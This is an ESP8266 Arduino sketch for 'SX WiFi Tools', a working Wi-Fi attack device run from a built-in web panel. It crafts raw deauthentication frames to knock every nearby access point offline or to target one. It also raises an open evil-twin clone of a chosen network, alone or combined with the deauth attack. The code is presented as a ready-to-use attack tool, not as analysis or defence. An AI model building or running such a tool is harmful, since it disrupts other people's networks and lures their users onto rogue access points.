extern "C" {
#include "user_interface.h"
}

#include <ESP8266WiFi.h>
#include <ESP8266WebServer.h>
#include <ESP8266mDNS.h>

#define MAX_NETWORKS 20
#define AP_SSID      "SX-WiFi-Tools"
#define AP_PASS      "sxcyber123"
#define AP_CHANNEL   1

uint8_t deauth_frame[26] = {
  0xC0, 0x00,
  0x00, 0x00,
  0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00,
  0x07, 0x00
};

struct Network {
  String ssid;
  uint8_t bssid[6];
  int32_t rssi;
  uint8_t channel;
  String enc;
};

Network networks[MAX_NETWORKS];
int networkCount = 0;
int selectedNetwork = -1;
int cloneCount = 5;

bool runningJammer = false;
bool runningDeauth = false;
bool runningClone = false;
bool runningCombined = false;

unsigned long lastDeauthTime = 0;
unsigned long lastStatusUpdate = 0;

String statusLog = "";

ESP8266WebServer server(80);

void logStatus(String msg) {
  statusLog = "[" + String(millis() / 1000) + "s] " + msg + "\n" + statusLog;
  if (statusLog.length() > 2000) statusLog = statusLog.substring(0, 2000);
}

void sendDeauthFrame(uint8_t* bssid, uint8_t channel) {
  wifi_set_channel(channel);
  memcpy(&deauth_frame[4], "\xFF\xFF\xFF\xFF\xFF\xFF", 6);
  memcpy(&deauth_frame[10], bssid, 6);
  memcpy(&deauth_frame[16], bssid, 6);
  wifi_send_pkt_freedom(deauth_frame, 26, 0);
  deauth_frame[4] = bssid[0]; deauth_frame[5] = bssid[1];
  deauth_frame[6] = bssid[2]; deauth_frame[7] = bssid[3];
  deauth_frame[8] = bssid[4]; deauth_frame[9] = bssid[5];
  memcpy(&deauth_frame[10], "\xFF\xFF\xFF\xFF\xFF\xFF", 6);
  wifi_send_pkt_freedom(deauth_frame, 26, 0);
}

void doJammerAll() {
  for (int i = 0; i < networkCount; i++) {
    for (int j = 0; j < 5; j++) {
      sendDeauthFrame(networks[i].bssid, networks[i].channel);
    }
  }
  logStatus("Jammer: Deauthed " + String(networkCount) + " APs");
}

void doDeauthTarget() {
  if (selectedNetwork < 0) return;
  for (int j = 0; j < 10; j++) {
    sendDeauthFrame(networks[selectedNetwork].bssid, networks[selectedNetwork].channel);
  }
}

void doScan() {
  WiFi.mode(WIFI_AP_STA);
  WiFi.disconnect();
  delay(100);
  int found = WiFi.scanNetworks(false, true);
  networkCount = min(found, MAX_NETWORKS);
  for (int i = 0; i < networkCount; i++) {
    networks[i].ssid = WiFi.SSID(i);
    uint8_t* b = WiFi.BSSID(i);
    memcpy(networks[i].bssid, b, 6);
    networks[i].rssi = WiFi.RSSI(i);
    networks[i].channel = WiFi.channel(i);
    uint8_t enc = WiFi.encryptionType(i);
    networks[i].enc = (enc == ENC_TYPE_NONE) ? "Open" :
                      (enc == ENC_TYPE_WEP)  ? "WEP"  :
                      (enc == ENC_TYPE_TKIP) ? "WPA"  :
                      (enc == ENC_TYPE_CCMP) ? "WPA2" : "?";
  }
  WiFi.scanDelete();
  WiFi.mode(WIFI_AP);
  WiFi.softAP(AP_SSID, AP_PASS, AP_CHANNEL);
  logStatus("Scan complete: " + String(networkCount) + " networks found");
}

String getEncBadge(String enc) {
  if (enc == "Open") return "<span style='color:#ff4444'>Open</span>";
  if (enc == "WEP")  return "<span style='color:#ffaa00'>WEP</span>";
  return "<span style='color:#44ff88'>" + enc + "</span>";
}

String bssidToStr(uint8_t* b) {
  char buf[18];
  snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
    b[0], b[1], b[2], b[3], b[4], b[5]);
  return String(buf);
}

String buildPage(String content) {
  String html = R"rawhtml(
<!DOCTYPE html>
<html>
<head>
<meta charset='UTF-8'>
<meta name='viewport' content='width=device-width,initial-scale=1'>
<title>SX WiFi Tools</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;}
body{background:#0a0a0f;color:#e0e0e0;font-family:'Courier New',monospace;min-height:100vh;}
.header{background:linear-gradient(135deg,#1a1a2e,#16213e);padding:16px 20px;border-bottom:2px solid #00ff88;display:flex;align-items:center;justify-content:space-between;}
.logo{color:#00ff88;font-size:1.4em;font-weight:bold;letter-spacing:2px;}
.subtitle{color:#666;font-size:0.75em;}
.nav{display:flex;gap:8px;flex-wrap:wrap;padding:12px 20px;background:#0d0d1a;border-bottom:1px solid #1a1a3a;}
.nav a{color:#00aaff;text-decoration:none;padding:6px 14px;border:1px solid #00aaff33;border-radius:4px;font-size:0.85em;transition:all 0.2s;}
.nav a:hover,.nav a.active{background:#00aaff22;border-color:#00aaff;color:#00ddff;}
.container{max-width:900px;margin:0 auto;padding:20px;}
.card{background:#111122;border:1px solid #1a1a3a;border-radius:8px;padding:20px;margin-bottom:16px;}
.card-title{color:#00ff88;font-size:1em;font-weight:bold;margin-bottom:14px;border-bottom:1px solid #1a1a3a;padding-bottom:8px;letter-spacing:1px;}
table{width:100%;border-collapse:collapse;}
th{color:#00aaff;text-align:left;padding:8px 10px;border-bottom:2px solid #1a1a3a;font-size:0.8em;}
td{padding:7px 10px;border-bottom:1px solid #111133;font-size:0.82em;}
tr:hover td{background:#0d0d22;}
.btn{display:inline-block;padding:7px 16px;border-radius:4px;border:none;cursor:pointer;font-family:inherit;font-size:0.82em;font-weight:bold;text-decoration:none;transition:all 0.2s;}
.btn-green{background:#00ff88;color:#000;}
.btn-green:hover{background:#00cc66;}
.btn-red{background:#ff3344;color:#fff;}
.btn-red:hover{background:#cc2233;}
.btn-blue{background:#0066ff;color:#fff;}
.btn-blue:hover{background:#0044cc;}
.btn-yellow{background:#ffaa00;color:#000;}
.btn-yellow:hover{background:#cc8800;}
.btn-purple{background:#8833ff;color:#fff;}
.btn-purple:hover{background:#6611cc;}
.status-box{background:#050510;border:1px solid #1a1a3a;border-radius:4px;padding:12px;font-size:0.78em;line-height:1.6;max-height:200px;overflow-y:auto;white-space:pre-wrap;color:#88ff88;}
.badge-run{background:#00ff8822;color:#00ff88;border:1px solid #00ff8844;padding:2px 10px;border-radius:12px;font-size:0.75em;}
.badge-stop{background:#ff333322;color:#ff4444;border:1px solid #ff444444;padding:2px 10px;border-radius:12px;font-size:0.75em;}
.info-row{display:flex;gap:16px;flex-wrap:wrap;margin-bottom:12px;}
.info-item{background:#0d0d1a;border:1px solid #1a1a3a;border-radius:4px;padding:10px 16px;text-align:center;}
.info-label{color:#666;font-size:0.7em;margin-bottom:4px;}
.info-value{color:#00ff88;font-size:1.1em;font-weight:bold;}
select,input[type=number]{background:#0d0d1a;border:1px solid #1a1a3a;color:#e0e0e0;padding:6px 10px;border-radius:4px;font-family:inherit;font-size:0.85em;}
form{display:inline;}
.row-selected{background:#001a0d !important;}
.rssi-bar{display:inline-block;height:8px;border-radius:2px;background:#00ff88;vertical-align:middle;}
</style>
</head>
<body>
<div class='header'>
  <div>
    <div class='logo'>⚡ SX WiFi Tools</div>
    <div class='subtitle'>SX Ardu Cyber Project</div>
  </div>
  <div>)rawhtml";

  String mode = "IDLE";
  String modeClass = "badge-stop";
  if (runningJammer) { mode = "JAMMER"; modeClass = "badge-run"; }
  else if (runningCombined) { mode = "COMBINED"; modeClass = "badge-run"; }
  else if (runningDeauth) { mode = "DEAUTH"; modeClass = "badge-run"; }
  else if (runningClone) { mode = "CLONE"; modeClass = "badge-run"; }

  html += "<span class='" + modeClass + "'>" + mode + "</span>";
  html += R"rawhtml(
  </div>
</div>
<div class='nav'>
  <a href='/'>Home</a>
  <a href='/scan'>Scan</a>
  <a href='/networks'>Networks</a>
  <a href='/attack'>Attack</a>
  <a href='/status'>Status</a>
  <a href='/stop'>⬛ STOP ALL</a>
</div>
<div class='container'>
)rawhtml";
  html += content;
  html += "</div></body></html>";
  return html;
}

void handleRoot() {
  String c = "<div class='card'><div class='card-title'>SYSTEM STATUS</div>";
  c += "<div class='info-row'>";
  c += "<div class='info-item'><div class='info-label'>Networks Found</div><div class='info-value'>" + String(networkCount) + "</div></div>";
  c += "<div class='info-item'><div class='info-label'>Target</div><div class='info-value'>" + (selectedNetwork >= 0 ? networks[selectedNetwork].ssid : "None") + "</div></div>";
  c += "<div class='info-item'><div class='info-label'>Clone Count</div><div class='info-value'>" + String(cloneCount) + "</div></div>";
  c += "<div class='info-item'><div class='info-label'>Uptime</div><div class='info-value'>" + String(millis()/1000) + "s</div></div>";
  c += "</div></div>";

  c += "<div class='card'><div class='card-title'>QUICK ACTIONS</div>";
  c += "<a href='/scan' class='btn btn-blue'>🔍 Scan Networks</a> ";
  c += "<a href='/attack?mode=jammer' class='btn btn-red'>💥 Jammer All</a> ";
  c += "<a href='/attack' class='btn btn-yellow'>🎯 Attack Panel</a> ";
  c += "<a href='/stop' class='btn btn-green'>⬛ Stop All</a>";
  c += "</div>";

  c += "<div class='card'><div class='card-title'>LOG</div><div class='status-box'>" + statusLog + "</div></div>";
  server.send(200, "text/html", buildPage(c));
}

void handleScan() {
  doScan();
  server.sendHeader("Location", "/networks");
  server.send(302);
}

void handleNetworks() {
  String c = "<div class='card'><div class='card-title'>DISCOVERED NETWORKS (" + String(networkCount) + ")</div>";
  if (networkCount == 0) {
    c += "<p>No networks. <a href='/scan' class='btn btn-blue'>Scan Now</a></p>";
  } else {
    c += "<table><tr><th>#</th><th>SSID</th><th>BSSID</th><th>CH</th><th>RSSI</th><th>ENC</th><th>ACTION</th></tr>";
    for (int i = 0; i < networkCount; i++) {
      bool sel = (i == selectedNetwork);
      c += "<tr" + String(sel ? " class='row-selected'" : "") + ">";
      c += "<td>" + String(i + 1) + "</td>";
      c += "<td>" + networks[i].ssid + (sel ? " ◀" : "") + "</td>";
      c += "<td>" + bssidToStr(networks[i].bssid) + "</td>";
      c += "<td>" + String(networks[i].channel) + "</td>";
      int rssi = networks[i].rssi;
      int barW = map(rssi, -100, -30, 2, 50);
      barW = constrain(barW, 2, 50);
      c += "<td><span class='rssi-bar' style='width:" + String(barW) + "px'></span> " + String(rssi) + "</td>";
      c += "<td>" + getEncBadge(networks[i].enc) + "</td>";
      c += "<td><a href='/select?id=" + String(i) + "' class='btn btn-green'>Select</a></td>";
      c += "</tr>";
    }
    c += "</table>";
  }
  c += "</div>";
  c += "<div class='card'><div class='card-title'>ACTIONS</div>";
  c += "<a href='/scan' class='btn btn-blue'>🔄 Re-Scan</a>";
  c += "</div>";
  server.send(200, "text/html", buildPage(c));
}

void handleSelect() {
  if (server.hasArg("id")) {
    int id = server.arg("id").toInt();
    if (id >= 0 && id < networkCount) {
      selectedNetwork = id;
      logStatus("Target selected: " + networks[id].ssid + " [" + bssidToStr(networks[id].bssid) + "]");
    }
  }
  server.sendHeader("Location", "/networks");
  server.send(302);
}

void handleAttack() {
  if (server.hasArg("mode")) {
    String mode = server.arg("mode");
    if (mode == "jammer") {
      wifi_promiscuous_enable(1);
      runningJammer = true;
      runningDeauth = false;
      runningClone = false;
      runningCombined = false;
      logStatus("JAMMER ALL started — targeting " + String(networkCount) + " APs");
      server.sendHeader("Location", "/");
      server.send(302);
      return;
    }
    if (mode == "deauth") {
      if (selectedNetwork < 0) {
        server.sendHeader("Location", "/networks");
        server.send(302);
        return;
      }
      wifi_promiscuous_enable(1);
      runningDeauth = true;
      runningJammer = false;
      runningClone = false;
      runningCombined = false;
      logStatus("DEAUTH started on: " + networks[selectedNetwork].ssid);
      server.sendHeader("Location", "/");
      server.send(302);
      return;
    }
    if (mode == "clone") {
      if (selectedNetwork < 0) {
        server.sendHeader("Location", "/networks");
        server.send(302);
        return;
      }
      if (server.hasArg("count")) cloneCount = constrain(server.arg("count").toInt(), 1, 20);
      runningClone = true;
      runningJammer = false;
      runningDeauth = false;
      runningCombined = false;
      WiFi.mode(WIFI_AP);
      WiFi.softAP(networks[selectedNetwork].ssid.c_str(), "", networks[selectedNetwork].channel, 0);
      logStatus("CLONE started: " + networks[selectedNetwork].ssid + " x" + String(cloneCount));
      server.sendHeader("Location", "/");
      server.send(302);
      return;
    }
    if (mode == "combined") {
      if (selectedNetwork < 0) {
        server.sendHeader("Location", "/networks");
        server.send(302);
        return;
      }
      if (server.hasArg("count")) cloneCount = constrain(server.arg("count").toInt(), 1, 20);
      wifi_promiscuous_enable(1);
      WiFi.mode(WIFI_AP);
      WiFi.softAP(networks[selectedNetwork].ssid.c_str(), "", networks[selectedNetwork].channel, 0);
      runningCombined = true;
      runningJammer = false;
      runningDeauth = false;
      runningClone = false;
      logStatus("COMBINED started: deauth + clone " + networks[selectedNetwork].ssid);
      server.sendHeader("Location", "/");
      server.send(302);
      return;
    }
  }

  String tgt = (selectedNetwork >= 0) ? networks[selectedNetwork].ssid : "<span style='color:#ff4444'>None selected</span>";
  String c = "<div class='card'><div class='card-title'>ATTACK PANEL</div>";
  c += "<p>Current Target: <b>" + tgt + "</b></p><br>";

  c += "<div class='card'><div class='card-title'>1 — JAMMER: ALL APs</div>";
  c += "<p>Sends deauth frames to all discovered APs simultaneously.</p><br>";
  c += "<a href='/attack?mode=jammer' class='btn btn-red'>💥 START JAMMER ALL</a>";
  c += "</div>";

  c += "<div class='card'><div class='card-title'>2 — DEAUTH TARGET</div>";
  c += "<p>Continuously deauths all clients of the selected target AP.</p><br>";
  c += "<a href='/attack?mode=deauth' class='btn btn-red'>🎯 START DEAUTH</a>";
  c += "</div>";

  c += "<div class='card'><div class='card-title'>3 — CLONE AP</div>";
  c += "<p>Creates cloned copies of the selected AP SSID.</p><br>";
  c += "<form action='/attack' method='get'><input type='hidden' name='mode' value='clone'>";
  c += "Clone Count: <input type='number' name='count' value='" + String(cloneCount) + "' min='1' max='20'> ";
  c += "<button type='submit' class='btn btn-yellow'>📡 START CLONE</button></form>";
  c += "</div>";

  c += "<div class='card'><div class='card-title'>4 — COMBINED MODE</div>";
  c += "<p>Clones target AP SSID + continuously deauths the real AP simultaneously.</p><br>";
  c += "<form action='/attack' method='get'><input type='hidden' name='mode' value='combined'>";
  c += "Clone Count: <input type='number' name='count' value='" + String(cloneCount) + "' min='1' max='20'> ";
  c += "<button type='submit' class='btn btn-purple'>⚡ START COMBINED</button></form>";
  c += "</div>";

  server.send(200, "text/html", buildPage(c));
}

void handleStop() {
  wifi_promiscuous_enable(0);
  WiFi.softAPdisconnect(false);
  WiFi.mode(WIFI_AP);
  WiFi.softAP(AP_SSID, AP_PASS, AP_CHANNEL);
  runningJammer = false;
  runningDeauth = false;
  runningClone = false;
  runningCombined = false;
  logStatus("ALL OPERATIONS STOPPED");
  server.sendHeader("Location", "/");
  server.send(302);
}

void handleStatusPage() {
  String c = "<div class='card'><div class='card-title'>LIVE STATUS</div>";
  c += "<div class='info-row'>";

  auto badge = [](bool r, const char* n) -> String {
    return String("<div class='info-item'><div class='info-label'>") + n +
           "</div><div class='info-value'><span class='" +
           (r ? "badge-run'>ON" : "badge-stop'>OFF") + "</span></div></div>";
  };

  c += badge(runningJammer, "Jammer All");
  c += badge(runningDeauth, "Deauth Target");
  c += badge(runningClone, "Clone AP");
  c += badge(runningCombined, "Combined");
  c += "</div>";

  c += "<div class='card-title' style='margin-top:14px'>LOG</div>";
  c += "<div class='status-box'>" + statusLog + "</div>";
  c += "</div>";
  c += "<meta http-equiv='refresh' content='3'>";
  server.send(200, "text/html", buildPage(c));
}

void setup() {
  Serial.begin(115200);
  Serial.println("\n[SX WiFi Tools - WebUI] Starting...");

  WiFi.mode(WIFI_AP);
  WiFi.softAP(AP_SSID, AP_PASS, AP_CHANNEL);

  IPAddress ip = WiFi.softAPIP();
  Serial.print("AP IP: ");
  Serial.println(ip);
  Serial.println("SSID: " + String(AP_SSID));
  Serial.println("PASS: " + String(AP_PASS));
  Serial.println("URL:  http://" + ip.toString());

  MDNS.begin("sx-wifi");

  server.on("/", handleRoot);
  server.on("/scan", handleScan);
  server.on("/networks", handleNetworks);
  server.on("/select", handleSelect);
  server.on("/attack", handleAttack);
  server.on("/stop", handleStop);
  server.on("/status", handleStatusPage);
  server.begin();

  logStatus("SX WiFi Tools WebUI started");
  logStatus("AP: " + String(AP_SSID) + " | IP: " + ip.toString());
}

void loop() {
  server.handleClient();
  MDNS.update();

  if (millis() - lastDeauthTime > 100) {
    if (runningJammer) doJammerAll();
    if (runningDeauth && selectedNetwork >= 0) doDeauthTarget();
    if (runningCombined && selectedNetwork >= 0) doDeauthTarget();
    lastDeauthTime = millis();
  }

  delay(10);
}
